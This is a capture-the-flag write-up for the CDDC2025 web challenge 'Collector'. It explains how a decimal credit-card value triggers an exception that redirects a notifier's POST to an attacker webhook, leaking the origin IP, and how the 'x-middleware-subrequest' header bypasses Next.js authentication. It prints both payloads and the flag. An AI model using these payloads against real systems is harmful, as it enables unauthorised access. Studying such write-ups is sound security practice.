# Collector

- Category: Web
- Points: 300? or 500
- Mostly done by: @carlvoller, @xenosf

## Challenge Description:
[Challenge Description]

## Files Attached:
[If any, list them here - paste source code but link binaries]

## Solution:

### Background
Via the docker compose, we notice that there are 4 services, 2 of which have exposed ports (80 and 31337). We are also given a url where the service is hosted, but it is protected behind Cloudflare Proxy, only allowing us to visit the `collector` service

The `collector` service (exposed on port 80) run a php server will return a `418 I'm a Teapot` unless you send a POST request with the following json body:
```jsonc
{
    "name": "some name",
    "ssn": 1, // some numeric number
    "creditcard": 123456, // some numeric number, has to be >6 digits for "regular functionality
    "noty": "some url here" // by default, should be telegram/discord as options
}
```

This post request will then be recorded in the postgres database, where it is read by the `app.py` `noty` service. This service scans the database every 30 seconds for new entries, sends off the appropriate notification containing the user's data, then marks it as processed.

Lastly, the `admin` service (exposed on port 31337) hosts a login page, and once authenticated, allows you to retrieve the flag.

### Observations

#### `admin` service

The `admin` service uses `next` and `next-auth`, specifically `next@15.1.0` which is vulnerable to an auth bypass laid out in [CVE-2025-29227](https://threatprotect.qualys.com/2025/03/25/next-js-middleware-authorization-bypass-vulnerability-cve-2025-29927/). If visiting `/admin` with the `x-middleware-subrequest` header set to `middleware:middleware:middleware:middleware:middleware`, authentication is bypassed and you can retrieve the flag.

#### `noty` service

By default, the URL saved in the database will be looked up and compared to 2 possible values: [`telegram`, `discord`]. If the `url` field is neither of those, it will default to sending your information to telegram.

However, while the logic to check which URL to send with as well as preparing the information to send is wrapped in a try-except statement, the actual sending of the post request is not within the try-except. This allows us to send a post request to an arbiturary URL if the try-except fails, as seen below:

```py
# code truncated
for row in rows:
    try:
        name, ssn, url, creditcard = (row[k] for k in ("name", "ssn", "url", "creditcard"))
        if not ssn:
            continue
        request_kwargs = {}
        data = f"Name: {name}, SSN: {ssn}, Card: {creditcard}\n"
        data += get_card_info(creditcard)
        url, headers, data = await get_webhook_info(conn, url, data)
        request_kwargs["headers"] = headers
        if headers:
            request_kwargs["json"] = data
        else:
            request_kwargs["data"] = data
    except Exception as e:
        print(f"EXCEPTION : {e}")
        traceback.print_exc()
    finally:
        await conn.execute("UPDATE victims SET sent = TRUE WHERE id = $1", row["id"])
    async with aiohttp.ClientSession() as session:
        try:
            await session.post(url, **request_kwargs)
        except Exception as e:
            print(f"EXCEPTION : {e}")
            traceback.print_exc()
```

We see that aside from `get_webhook_info`, which replaces the URL field with the defualt value of `telegram`, there is a call to `get_card_info`, which is defined as follows:

```py
def get_card_info(card_number: str):
    card_info = {
        'brand': 'Unknown',
        'type': 'Unknown'
    }

    if len(card_number) < 6 :
        return str(card_info)

    first_digit = int(card_number[0])
    first_two = int(card_number[:2])
    first_four = int(card_number[:4])
    first_six = int(card_number[:6])

    if first_digit == 4:
        card_info['brand'] = 'Visa'
    elif 51 <= first_two <= 55:
        card_info['brand'] = 'MasterCard'
    elif first_two == 34 or first_two == 37:
        card_info['brand'] = 'American Express'
    elif first_four == 6011 or 622126 <= first_six <= 622925 or 644 <= int(card_number[:3]) <= 649 or first_two == 65:
        card_info['brand'] = 'Discover'
    elif 3528 <= first_four <= 3589:
        card_info['brand'] = 'JCB'

    if card_info['brand'] == 'American Express':
        card_info['type'] = 'Credit'
    elif card_info['brand'] == 'Visa' or card_info['brand'] == 'MasterCard':
        card_info['type'] = 'Debit/Credit'
    elif card_info['brand'] == 'Discover':
        card_info['type'] = 'Credit'

    return str(card_info)
```

This function requires a string of numbers at least 6 digits long, but if it doesn't recognise the card, defaults to returning "Unknown" for both brand and type. However, if the function were to throw an exception, the URL retrieved from the database will not be overwritten, allowing for an arbitrary POST request.

Looking at the `index.php` code, we see that the `creditcard` field has to pass the `is_numeric` php function check. Looking at the documentation, we realise that while [is_numeric](https://www.php.net/manual/en/function.is-numeric.php) allows for decimal points as a numeric number, the `get_card_info` function will throw an error if it encounters a non-integer input as a string. As such, giving the `collector` service a payload such as the following will allow us to POST to any URL we desire, as seen below:

```json
{
    "name": "abc",
    "ssn": 123,
    "creditcard": 132.2334343,
    "noty": "https://webhook.site/0bf3ef6f-cd2d-40bb-8758-df9cba367cfb"
}
```

![](./webhook_post.png)

With this post request, the origin server's IP address is now leaked to us, allowing us to access the `admin` service on port 31337. By setting the request header `x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware`, we can then obtain the flag.

![](./flag.png)

## Flag:
`CDDC2025{PR0XY_DNS_L0V3DH_PLZ_SL33P}`